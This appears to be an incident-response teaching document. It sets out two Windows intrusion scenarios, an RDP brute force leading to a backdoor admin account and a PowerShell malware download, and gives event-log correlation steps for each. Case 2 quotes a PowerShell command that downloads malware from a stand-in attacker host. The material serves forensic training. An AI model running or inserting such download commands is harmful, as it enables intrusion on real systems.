# Real-World Incident Scenarios

## Case 1: RDP Brute Force → Backdoor User

**Attack Timeline:**

```
14:30 - Failed RDP attempts from 203.0.113.55
        Target: Administrator account
        Event 4625 (Logon Type 10, many failures)

14:35 - Successful RDP logon
        From: 203.0.113.55
        User: Administrator
        Event 4624 (Logon Type 10)
        Logon ID: 0x5D6AC

14:36 - New user account created
        Created by: Administrator (Logon ID 0x5D6AC)
        Account name: backup_user
        Event 4720

14:37 - User added to group
        backup_user added to Administrators
        Event 4732

14:38 - Malware execution
        Parent: cmd.exe (from Administrator session)
        Process: malware.exe
        Sysmon Event 1

14:40 - Network connection
        To: 203.0.113.55:4444
        Process: malware.exe
        Sysmon Event 3
```

**Investigation Steps:**
1. Filter 4625 for type 10, Administrator failures
2. Find corresponding 4624
3. Extract Logon ID
4. Find 4720 events with same Logon ID
5. Find 4732 events (group additions)
6. Correlate with Sysmon process execution

---

## Case 2: Malware Download via PowerShell

**Evidence:**

PowerShell history shows:
```
Invoke-WebRequest http://attacker.com/malware.exe -OutPath C:\Temp\malware.exe
Sysmon Event 3 → Network connection to attacker.com
Sysmon Event 11 → File created: C:\Temp\malware.exe
Sysmon Event 1 → malware.exe executed
```

**Investigation:**
1. Check PowerShell history (all users)
2. Correlate network event (Sysmon 3)
3. Find file creation (Sysmon 11)
4. Trace process execution chain (Sysmon 1)
5. Check parent process (likely powershell.exe)

